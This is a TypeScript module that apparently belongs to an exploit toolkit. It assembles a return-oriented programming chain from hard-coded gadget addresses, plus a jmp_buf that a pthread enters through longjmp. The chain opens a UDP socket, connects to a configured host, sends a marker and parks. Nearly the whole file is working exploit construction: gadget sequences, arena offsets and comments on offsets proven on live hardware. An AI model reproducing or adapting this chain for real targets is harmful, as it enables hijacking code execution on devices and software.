/**
 * The pthread worker smoke: a serve chain and a jmp_buf poked into a
 * malloc'd arena (via `buildPoke`, `bootstrap.ts`), spawned by sdk
 * `pthread_create(thread, attr, start_routine, arg)` with
 * `start_routine = sdk longjmp body` and `arg = &J2`.
 *
 * This is also where the project's hardest-won layout rule — callee frames
 * overwrite chain words below `sp` — becomes a concrete, checkable thing: the worker runs this chain with `sp` pointing
 * at the chain's own first word (`build_pthread_jmpbuf` sets `pc`/`sp` to
 * it), and Socket/Connect/Send/SleepThread each push a REAL callee frame
 * below that `sp` before returning to the chain. If anything else the
 * worker needs (`fd_slot`, `sockaddr`, the markers, `J2` itself) sat too
 * close under the chain, that frame would stomp it -- the literal shape of
 * the 2026-12-27 stack-headroom crash the module's own comments describe.
 * `declarePthreadSmokeArena` below makes that an `Arena.verify()` failure
 * instead of a reboot.
 */

import {
  GADGET_BYTES,
  MAIN_CONNECT_PLT,
  MAIN_G_BLR_X8,
  MAIN_G_CALL_X8_ZERO_X3,
  MAIN_G_ENTRY,
  MAIN_G_LDP_X0_X1,
  MAIN_G_LDR_X0_W1_SP,
  MAIN_G_LDR_X0_X8,
  MAIN_G_MOV_X1_X19,
  MAIN_G_SIDEEFFECT_X8,
  MAIN_G_STORE_X0_X19,
  MAIN_SEND_PLT,
  MAIN_SOCKET_PLT,
  SDK_LONGJMP_BODY_VA,
  SDK_PTHREAD_CREATE_VA,
  SDK_SLEEP_VA,
} from '../violet/index.ts';
import { Arena, assertGadgetBytes, Base, Chain } from '../rop/index.ts';

const U64_MASK = (1n << 64n) - 1n;
function u64(v: bigint | number): bigint {
  const b = typeof v === 'number' ? BigInt(v) : v;
  return b & U64_MASK;
}

// --- sdk addresses used only by the pthread smoke test, already in @sv-chain/violet
export { SDK_PTHREAD_CREATE_VA as PTHREAD_CREATE_VA, SDK_LONGJMP_BODY_VA as LONGJMP_BODY_VA, SDK_SLEEP_VA };

// --- Arena layout, offsets from the malloc'd pointer P ---------------------
export const ARENA_THREAD_SLOT_OFF = 0x000; // pthread_t* out-param (8 B, written by pthread_create)
export const ARENA_FD_SLOT_OFF = 0x080; // UDP socket fd (8 B, written by the serve chain's Socket)
export const ARENA_SOCKADDR_OFF = 0x100; // sockaddr_in{pc_ip:port} (16 B, poked)
export const ARENA_MARKER_OFF = ARENA_SOCKADDR_OFF + 16; // 0x110: reply marker bytes, poked
export const ARENA_MARKER2_OFF = 0x130; // second reply marker (post-park survival gate)
export const ARENA_J2_OFF = 0x200; // worker entry jmp_buf J2 (0xB0 B, poked)
export const ARENA_SERVE_OFF = 0x400; // smoke chain words (poked low; NOT the high Recv-park placement)

export const PTHREAD_MARKER_DEFAULT = new TextEncoder().encode('PTOK');
/** No "sub sp" / stack-pivot gadget is in the catalogue, so there is no
 * backward-branching ROP loop; the park step is one long `SleepThread` call
 * instead of a busy loop. */
export const PTHREAD_PARK_NS_DEFAULT = 3_600_000_000_000n; // 1 hour

/**
 * Declares the pthread-smoke arena's regions and its one deep call (the
 * serve chain's Socket/Connect/Send/SleepThread sequence), per the module
 * comment above. `headroomBytes` is a conservative estimate of the deepest
 * callee frame those calls push (the sdk wrapper chain plus one or two
 * leaf frames) -- NOT independently measured on hardware here, unlike the
 * `floor`/region placements themselves, which are the live-proven offsets.
 * A looping resident chain (Recv-park, not in this package) cannot use this
 * low a placement at all: it has to sit lowest, with headroom under it.
 * `ARENA_SERVE_OFF` is for the legacy smoke chain, poked low, not Recv-park.
 */
export function declarePthreadSmokeArena(arenaBase: bigint, headroomBytes = 0x100): { readonly arena: Arena } {
  const arena = new Arena();
  arena.declare({ name: 'thread_slot', start: arenaBase + BigInt(ARENA_THREAD_SLOT_OFF), size: 8 });
  arena.declare({ name: 'fd_slot', start: arenaBase + BigInt(ARENA_FD_SLOT_OFF), size: 8 });
  const sockaddrAndMarkers = arena.declare({
    name: 'sockaddr+markers',
    start: arenaBase + BigInt(ARENA_SOCKADDR_OFF),
    size: ARENA_MARKER2_OFF + 8 - ARENA_SOCKADDR_OFF,
  });
  const j2 = arena.declare({ name: 'j2', start: arenaBase + BigInt(ARENA_J2_OFF), size: 0xb0 });
  const serve = arena.declare({ name: 'serve_chain', start: arenaBase + BigInt(ARENA_SERVE_OFF), size: 54 * 8 });
  void sockaddrAndMarkers;
  arena.declareDeepCall({ region: serve, headroomBytes, floor: j2.start + BigInt(j2.size) });
  arena.verify();
  return { arena };
}

export interface BuildPthreadServeChainOptions {
  readonly sleepNs?: bigint;
  readonly marker2Addr?: bigint;
  readonly marker2Len?: number;
  readonly parkForeverNs?: bigint;
}

/**
 * Returns the worker ROP chain words: Socket/Connect/Send(marker)/park.
 * Entered via `longjmp(&J2)` with `pc = mainBase + MAIN_G_ENTRY`,
 * `sp = this chain's own address` (per `buildPthreadJmpbuf`).
 */
export function buildPthreadServeChain(
  mainBase: bigint,
  sdkBase: bigint,
  options: {
    readonly fdSlotAddr: bigint;
    readonly sockaddrAddr: bigint;
    readonly markerAddr: bigint;
    readonly markerLen: number;
  } & BuildPthreadServeChainOptions,
): Chain {
  const sleepNs = options.sleepNs ?? PTHREAD_PARK_NS_DEFAULT;
  const parkForeverNs = options.parkForeverNs ?? PTHREAD_PARK_NS_DEFAULT;
  if ((options.marker2Addr === undefined) !== (options.marker2Len === undefined)) {
    throw new RangeError('marker2Addr and marker2Len must be given together');
  }
  // This chain's entry relies on MAIN_G_ENTRY reading x2 off the stack (so
  // passing 0 there gives Socket a clean third argument) -- confirm it is
  // still that gadget, not just a comment saying so, in case the constant
  // ever gets silently repointed.
  assertGadgetBytes(MAIN_G_ENTRY, 'e20740f9', GADGET_BYTES, 'MAIN_G_ENTRY (ldr x2,[sp,#8]; ...)');

  const main = new Base('main', mainBase);
  const sleepAddr = sdkBase + BigInt(SDK_SLEEP_VA);
  const chain = new Chain();

  // Entry: MAIN_G_ENTRY sets x2=0 (Socket's clean 3rd arg) + x19=fd_slot.
  chain.emit([main.at(MAIN_G_LDR_X0_W1_SP), 0n, 0n, options.fdSlotAddr], [
    'serve entry 0x396c40 next (0xe0e14)',
    'serve entry x2=0',
    'serve entry x20=0',
    'serve entry x19=fd_slot',
  ]);

  // Socket(AF_INET=2, SOCK_DGRAM=2, 0)
  chain.emit([2n, 2n, 0n, main.at(MAIN_G_SIDEEFFECT_X8)], ['serve x0=2 (AF_INET)', 'serve w1=2 (SOCK_DGRAM)', 'serve x29', 'serve next (0x1f5804)']);
  chain.emit([main.at(MAIN_G_BLR_X8), main.at(MAIN_SOCKET_PLT)], ['serve 0x1f5804 next (0x147450)', 'serve x8=Socket stub']);
  chain.emit([main.at(MAIN_G_STORE_X0_X19), 0n], ['serve 0x147450 next (0x1751f0)', 'serve spare']);
  chain.emit([main.at(MAIN_G_ENTRY), options.sockaddrAddr], ['serve 0x1751f0 next (0x396c40; str fd,[x19=fd_slot])', 'serve new x19=sockaddr']);

  // Connect(fd, &sockaddr, 16)
  chain.emit([main.at(MAIN_G_SIDEEFFECT_X8), 16n, 0n, options.sockaddrAddr], ['serve connect 0x396c40 next (0x1f5804)', 'serve connect x2=16', 'serve connect x20=0', 'serve connect x19=sockaddr']);
  chain.emit([main.at(MAIN_G_LDR_X0_X8), options.fdSlotAddr], ['serve connect 0x1f5804 next (0x1232f8)', 'serve connect x8=fd_slot']);
  chain.emit([main.at(MAIN_G_MOV_X1_X19), 0n], ['serve connect 0x1232f8 next (0xb6a340)', 'serve connect spare']);
  chain.emit([0n, main.at(MAIN_G_SIDEEFFECT_X8), 0n, 0n], ['serve connect x29', 'serve connect 0xb6a340 next (0x1f5804)', 'serve connect x20', 'serve connect x19']);
  chain.emit([main.at(MAIN_G_BLR_X8), main.at(MAIN_CONNECT_PLT)], ['serve connect 0x1f5804 next (0x147450)', 'serve connect x8=Connect stub']);
  chain.emit([main.at(MAIN_G_LDP_X0_X1), 0n], ['serve connect 0x147450 next (0x28e458; Send)', 'serve connect spare']);
  chain.assertWordCount(30);

  // Send(fd, marker_addr, marker_len, 0)
  chain.emit([0n, options.markerAddr, main.at(MAIN_G_ENTRY), 0n], ['serve send x0', 'serve send x1=marker_addr', 'serve send next (0x396c40)', 'serve send x19']);
  chain.emit([main.at(MAIN_G_SIDEEFFECT_X8), BigInt(options.markerLen), 0n, 0n], ['serve send 0x396c40 next (0x1f5804)', 'serve send x2=marker_len', 'serve send x20', 'serve send x19']);
  chain.emit([main.at(MAIN_G_LDR_X0_X8), options.fdSlotAddr], ['serve send 0x1f5804 next (0x1232f8)', 'serve send x8=fd_slot']);
  chain.emit([main.at(MAIN_G_SIDEEFFECT_X8), 0n], ['serve send 0x1232f8 next (0x1f5804)', 'serve send spare']);
  chain.emit([main.at(MAIN_G_CALL_X8_ZERO_X3), main.at(MAIN_SEND_PLT)], ['serve send 0x1f5804 next (0x583a0c)', 'serve send x8=Send stub']);
  chain.emit([main.at(MAIN_G_LDP_X0_X1), 0n], ['serve send 0x583a0c next (0x28e458; park)', 'serve send spare']);
  chain.assertWordCount(46);

  // Park: one long SleepThread(sleepNs); terminal [0,0] if it ever returns.
  chain.emit([u64(sleepNs), 0n, main.at(MAIN_G_SIDEEFFECT_X8), 0n], ['serve park x0=sleep_ns', 'serve park x1', 'serve park next (0x1f5804)', 'serve park x19']);
  chain.emit([main.at(MAIN_G_BLR_X8), sleepAddr], ['serve park 0x1f5804 next (0x147450)', 'serve park x8=sdk SleepThread body']);

  if (options.marker2Addr === undefined) {
    chain.emit([0n, 0n], ['serve park 0x147450 next (never returns)', 'serve park spare']);
    chain.assertWordCount(54);
    return chain;
  }

  chain.emit([main.at(MAIN_G_LDP_X0_X1), 0n], ['serve post-park next (0x28e458; send2)', 'serve post-park new x19=0']);
  chain.emit([0n, options.marker2Addr, main.at(MAIN_G_ENTRY), 0n], ['serve send2 x0', 'serve send2 x1=marker2_addr', 'serve send2 next (0x396c40)', 'serve send2 x19']);
  chain.emit([main.at(MAIN_G_SIDEEFFECT_X8), BigInt(options.marker2Len ?? 0), 0n, 0n], ['serve send2 0x396c40 next (0x1f5804)', 'serve send2 x2=marker2_len', 'serve send2 x20', 'serve send2 x19']);
  chain.emit([main.at(MAIN_G_LDR_X0_X8), options.fdSlotAddr], ['serve send2 0x1f5804 next (0x1232f8)', 'serve send2 x8=fd_slot']);
  chain.emit([main.at(MAIN_G_SIDEEFFECT_X8), 0n], ['serve send2 0x1232f8 next (0x1f5804)', 'serve send2 spare']);
  chain.emit([main.at(MAIN_G_CALL_X8_ZERO_X3), main.at(MAIN_SEND_PLT)], ['serve send2 0x1f5804 next (0x583a0c)', 'serve send2 x8=Send stub']);
  chain.emit([main.at(MAIN_G_LDP_X0_X1), 0n], ['serve send2 0x583a0c next (0x28e458; park forever)', 'serve send2 spare']);
  chain.emit([u64(parkForeverNs), 0n, main.at(MAIN_G_SIDEEFFECT_X8), 0n], ['serve park2 x0=park_forever_ns', 'serve park2 x1', 'serve park2 next (0x1f5804)', 'serve park2 x19']);
  chain.emit([main.at(MAIN_G_BLR_X8), sleepAddr], ['serve park2 0x1f5804 next (0x147450)', 'serve park2 x8=sdk SleepThread body']);
  chain.emit([0n, 0n], ['serve park2 0x147450 next (never returns)', 'serve park2 spare']);
  chain.assertWordCount(78);
  return chain;
}

/**
 * Returns the 0xB0-byte worker-entry jmp_buf J2: `x19 = fdSlotAddr`,
 * `pc = entryPc`, `sp = chainAddr`. Same field convention as every J/Jret
 * jmp_buf in this package (+0x00=x19, +0x58=pc, +0x68=sp); d8..d15 and the
 * other callee-saved slots stay zero.
 */
export function buildPthreadJmpbuf(fdSlotAddr: bigint, entryPc: bigint, chainAddr: bigint): Uint8Array {
  if (fdSlotAddr <= 0n || entryPc <= 0n || chainAddr <= 0n) {
    throw new RangeError('fdSlotAddr, entryPc and chainAddr must all be positive addresses');
  }
  const buf = new Uint8Array(0xb0);
  const view = new DataView(buf.buffer);
  view.setBigUint64(0x00, u64(fdSlotAddr), true);
  view.setBigUint64(0x58, u64(entryPc), true);
  view.setBigUint64(0x68, u64(chainAddr), true);
  return buf;
}
